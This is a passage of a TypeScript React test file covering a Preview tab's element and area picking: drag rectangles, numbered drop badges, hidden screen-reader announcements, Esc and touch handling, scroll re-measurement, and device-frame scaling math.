      act(() => s.overlay.click());
    }
    return { ...s, pointer, count, answer, drag };
  }
  const areaRect = () => host.querySelector<HTMLElement>(".preview-picks__area");
  // §4.10 announcements are screen reader only: the visually hidden live region, never the
  // visible notice line (that line is for problems).
  const live = () => host.querySelector("[data-testid=preview-picks-live]")?.textContent;
  const notice = () => host.querySelector(".preview-picks__notice")?.textContent;
  /** What sits above the Preview frame: a new visible line there pushes the page down. */
  const aboveFrame = () => {
    const out: string[] = [];
    for (let el = host.querySelector(".preview-tab__stage")?.previousElementSibling; el; el = el.previousElementSibling) {
      out.push(el.className);
    }
    return out;
  };
  const draft = () => [...useCodeViewer.getState().picks.values()].flat();

  it("a drag sends one pick-area with the rect and shows one numbered area pick; a short one is a click", async () => {
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = setup();
    s.pointer("pointerdown", 40, 30);
    s.pointer("pointermove", 140, 90);
    // Drawing: the hover style with a live size tag in console px (no element measured yet).
    expect(host.querySelector(".preview-picks__outline")?.getAttribute("style")).toContain("left: 10%");
    expect(host.querySelector(".preview-picks__tag")?.textContent).toBe("Area · 100×60");
    s.pointer("pointerup", 140, 90);
    act(() => s.overlay.click());
    expect(s.count("pick")).toBe(0);
    expect(s.count("pick-area")).toBe(1);
    const asked = s.last("pick-area") as unknown as { x: number; y: number; w: number; h: number };
    expect(asked.x).toBeCloseTo(.1);
    expect(asked.y).toBeCloseTo(.1);
    expect(asked.w).toBeCloseTo(.25);
    expect(asked.h).toBeCloseTo(.2);
    expect(host.querySelector(".preview-picks__tag")).toBeNull();
    s.answer();
    expect(host.querySelectorAll(".preview-picks__badge")).toHaveLength(1);
    expect(badge()?.textContent).toBe("1");
    expect(areaRect()?.style.left).toBe("10%");
    expect(areaRect()?.style.top).toBe("10%");
    expect(badge()?.style.left).toBe("10%");
    // The area shows as its rectangle, not as its container's hover outline.
    expect(host.querySelector(".preview-picks__outline")).toBeNull();
    expect(live()).toBe("Pick 1, area inside Hero section.");
    expect(notice()).toBeUndefined();
    expect(draft().map((p) => [p.chip.number, p.chip.name, p.chip.meta])).toEqual([[1, "Area", "Hero.tsx:12"]]);

    // Under 4 px of movement is a click: today's element pick.
    s.pointer("pointerdown", 200, 200);
    s.pointer("pointermove", 203, 202);
    s.pointer("pointerup", 203, 202);
    act(() => s.overlay.click());
    expect(s.count("pick")).toBe(1);
    expect(s.count("pick-area")).toBe(1);
  });

  it("the frame's top does not move after a drag or a drop: announcements stay hidden", async () => {
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = setup();
    const before = aboveFrame();
    expect(before).not.toContain("preview-picks__notice");
    s.drag();
    s.answer();
    expect(live()).toBe("Pick 1, area inside Hero section.");
    expect(aboveFrame()).toEqual(before);
    act(() => host.querySelector<HTMLButtonElement>("button.preview-picks__badge")!.click());
    expect(live()).toBe("Pick 1 dropped.");
    expect(aboveFrame()).toEqual(before);
    // A problem still shows as the visible line.
    s.drag();
    s.reply({ t: "pick-error" });
    expect(notice()).toBe("Could not pick this Preview area.");
  });

  it("Esc mid-drag sends nothing, announces Area cancelled and keeps Pick on", async () => {
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = setup();
    s.pointer("pointerdown", 40, 30);
    s.pointer("pointermove", 140, 90);
    act(() => { document.body.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true })); });
    expect(live()).toBe("Area cancelled.");
    expect(notice()).toBeUndefined();
    expect(host.querySelector(".preview-picks__tag")).toBeNull();
    s.pointer("pointerup", 140, 90);
    act(() => s.overlay.click());
    expect(s.count("pick") + s.count("pick-area")).toBe(0);
    expect(draft()).toEqual([]);
    expect(host.querySelector(".preview-picks__overlay")).not.toBeNull();
    // A second Esc (no drag) stops picking as before.
    act(() => { document.body.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true })); });
    expect(host.querySelector(".preview-picks__overlay")).toBeNull();
  });

  it("the size tag reads page px once an element was measured, and the rectangle follows scroll and layout", async () => {
    vi.useFakeTimers();
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = setup();
    s.pointer("pointermove", 100, 100);
    // A device frame at half scale: 400×300 page px across half the stream.
    s.reply({ t: "pick-hover", cursor: { ...section, size: [400, 300] } });
    s.pointer("pointerdown", 40, 30);
    s.pointer("pointermove", 140, 90);
    expect(host.querySelector(".preview-picks__tag")?.textContent).toBe("Area · 200×120");
    s.pointer("pointerup", 140, 90);
    s.answer();
    expect(areaRect()?.style.top).toBe("10%");
    s.locate([0, 0, .5, .5]);   // the set's own measurement after the pick
    expect(areaRect()?.style.top).toBe("10%");
    // A scroll hides the rectangle and its badge until measured again in the new epoch.
    act(() => { s.overlay.dispatchEvent(new WheelEvent("wheel", { deltaY: 30, bubbles: true, cancelable: true })); });
    expect(areaRect()).toBeNull();
    expect(badge()).toBeNull();
    await act(async () => { await vi.advanceTimersByTimeAsync(SETTLE_MS); });
    s.locate([0, -.05, .5, .45]);   // the container moved up: the area moves with it
    expect(areaRect()?.style.top).toBe("5%");
    // A layout change (a new frame) measures again.
    s.deliver({ t: "frame" });
    await act(async () => { await vi.advanceTimersByTimeAsync(200); });
    s.locate([.2, .3, .7, .8]);
    expect(parseFloat(areaRect()!.style.left)).toBeCloseTo(30);
    expect(parseFloat(areaRect()!.style.top)).toBeCloseTo(40);
    // Clamped to the visible page: partly above the top starts at 0.
    s.deliver({ t: "frame" });
    await act(async () => { await vi.advanceTimersByTimeAsync(200); });
    s.locate([0, -.2, .5, .3]);
    expect(areaRect()?.style.top).toBe("0%");
    expect(badge()?.style.top).toBe("0%");
    s.deliver({ t: "moved" });
    expect(areaRect()).toBeNull();
  });

  it("clicking an area badge drops it; clicking its container picks the element as today", async () => {
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = setup();
    s.drag();
    s.answer();
    // A click on the containing element adds an element pick; the area stays.
    act(() => s.overlay.click());
    s.reply({ cursor: section, line: 12, untrusted: AREA_SOURCE });
    expect(draft().map((p) => [p.chip.number, p.chip.name])).toEqual([[1, "Area"], [2, "Section"]]);
    expect(host.querySelectorAll(".preview-picks__badge")).toHaveLength(2);
    const areaBadge = host.querySelector<HTMLButtonElement>("button.preview-picks__badge")!;
    expect(areaBadge.getAttribute("aria-label")).toBe("Drop pick 1");
    act(() => areaBadge.click());
    expect(live()).toBe("Pick 1 dropped.");
    expect(notice()).toBeUndefined();
    expect(areaRect()).toBeNull();
    expect(draft().map((p) => p.chip.number)).toEqual([2]);
    // The element pick still drops by clicking its element again.
    act(() => s.overlay.click());
    s.reply({ cursor: section, line: 12, untrusted: AREA_SOURCE });
    expect(draft()).toEqual([]);
  });

  it("does not draw while the text editor is open", async () => {
    fakeSession(stateOf(server()));
    const { usePreviewPicks } = await import("./PreviewPicks");
    let api_: ReturnType<typeof usePreviewPicks> | undefined;
    function Probe() {
      api_ = usePreviewPicks("app", "app|run", true, false, true);
      return <div ref={api_.frame}><iframe title="p" src="http://localhost:7/" />{api_.overlay}</div>;
    }
    await render(<Probe />);
    const overlay = host.querySelector<HTMLElement>(".preview-picks__overlay")!;
    sized(overlay);
    const post = vi.spyOn(host.querySelector("iframe")!.contentWindow!, "postMessage").mockImplementation(() => {});
    const pointer = (type: string, x: number, y: number) => act(() => {
      overlay.dispatchEvent(new PointerEvent(type, { bubbles: true, pointerId: 1, pointerType: "mouse", button: 0, clientX: x, clientY: y }));
    });
    pointer("pointerdown", 40, 30);
    pointer("pointermove", 140, 90);
    pointer("pointerup", 140, 90);
    expect(host.textContent).not.toContain("Area ·");
    expect(post.mock.calls.some((c) => (c[0] as { t: string }).t === "pick-area")).toBe(false);
    expect(api_?.cancelArea()).toBe(false);
  });

  it("touch: Element · Area; in Area one finger draws, two scroll; Parent and Child are disabled for an area", async () => {
    vi.stubGlobal("matchMedia", (query: string) => ({
      matches: query === "(pointer: coarse)", addEventListener() {}, removeEventListener() {},
    }));
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    expect(button("Element").getAttribute("aria-pressed")).toBe("true");
    expect(host.textContent).toContain("Tap to pick · Tap a pick again to drop · Done to stop");
    act(() => button("Area").click());
    expect(button("Area").getAttribute("aria-pressed")).toBe("true");
    expect(host.textContent).toContain("Drag to mark an area · Tap its number to drop · Done to stop");
    const s = setup();
    const finger = (type: string, id: number, x: number, y: number) =>
      s.pointer(type, x, y, { pointerId: id, pointerType: "touch" });
    finger("pointerdown", 1, 40, 30);
    finger("pointermove", 1, 140, 90);
    expect(host.querySelector(".preview-picks__tag")?.textContent).toBe("Area · 100×60");
    expect(s.last("pick-scroll")).toBeUndefined();
    finger("pointerup", 1, 140, 90);
    act(() => s.overlay.click());
    expect(s.count("pick-area")).toBe(1);
    expect(s.count("pick")).toBe(0);
    s.answer();
    expect(host.textContent).toContain("Picked: Area");
    expect(button("Parent").disabled).toBe(true);
    expect(button("Child").disabled).toBe(true);   // the section has a child, but this is an area

    // Two fingers scroll the page and draw nothing.
    finger("pointerdown", 2, 40, 200);
    finger("pointerdown", 3, 60, 200);
    finger("pointermove", 3, 60, 170);
    expect(s.last("pick-scroll")).toMatchObject({ dx: 0, dy: 30 });
    expect(host.querySelector(".preview-picks__tag")).toBeNull();
    finger("pointerup", 3, 60, 170);
    finger("pointerup", 2, 40, 200);
    act(() => s.overlay.click());
    expect(s.count("pick-area")).toBe(1);
    expect(s.count("pick")).toBe(0);
    // The choice stays until Pick ends.
    const pick = host.querySelector<HTMLButtonElement>("[data-testid=preview-pick]")!;
    act(() => pick.click());
    act(() => pick.click());
    expect(button("Element").getAttribute("aria-pressed")).toBe("true");
  });

  it("a variation flip brings the area itself into view, not only its container", async () => {
    vi.useFakeTimers();
    width = 700;
    resetTurnPicks();
    const session = chatStore.createSession().id;
    fakeSession(stateOf(server()));
    act(() => useTurnUndoStore.setState({ rows: { [session]: [{
      turn: "t2", task: "task-2", preview: true, at: 200, project: "app", paths: ["src/Hero.tsx"], not_undoable: [],
      changed_during_turn: [], captured_during_command: [], unrecorded: [], undone_paths: [], redoable: false,
    }] } }));
    vi.spyOn(api, "fsVariants").mockResolvedValue({ turn: "t2", active: "b2", max: 4, not_included: [], variants: [
      { id: "original", label: "Original", at: 1, active: false, paths: ["src/Hero.tsx"] },
      { id: "b2", label: "Tighter", at: 3, active: true, paths: ["src/Hero.tsx"] },
    ] as VariantRow[] });
    await render(<PreviewTab project="app" />);
    await flush();
    act(() => button("Pick").click());
    const s = setup();
    s.drag();
    s.answer();
    s.locate([0, 0, .5, .5]);
    const draftNow = useCodeViewer.getState().picks.get(session)!;
    expect(draftNow[0].area).toBeDefined();
    act(() => {
      recordTurnPicks(session, "task-2", draftNow);
      removePicks(session, draftNow);
    });
    act(() => { window.dispatchEvent(new CustomEvent(VARIATION_FLIPPED, { detail: { session, turn: "t2", variant: "original" } })); });
    await act(async () => { await vi.advanceTimersByTimeAsync(SETTLE_MS); });
    const reveal = s.last("pick-locate")!;
    expect(reveal.picks).toEqual([expect.objectContaining({ handle: "hero", reveal: true })]);
    // A tall container scrolled into view at its bottom: the area near its top is still above.
    s.locate([0, -2, .5, 1], reveal);
    const scrolled = s.last("pick-scroll")!;
    expect(scrolled.dx).toBe(0);
    expect(scrolled.dy).toBeCloseTo(-1.9 * 300);
    resetTurnPicks();
    resetTurnUndoStore();
    resetVariationsStore();
  });
});

describe("device frame math", () => {
  it("picks the layout from the pane width", () => {
    expect(previewLayout(0)).toBe("full");
    expect(previewLayout(1200)).toBe("full");
    expect(previewLayout(700)).toBe("compact");
    expect(previewLayout(360)).toBe("phone");
  });

  it("fits the device without upscaling and states the scale in text", () => {
    const fit = frameFit(242, 2000, 390, 844);
    expect(fit.width).toBe(242);
    expect(scaleLabel("Phone 390", fit.scale)).toBe("Phone 390 · shown at 62%");
    expect(frameFit(4000, 4000, 390, 844).scale).toBe(1);
    expect(scaleLabel("Phone 390", 0)).toBe("Phone 390");
  });
});
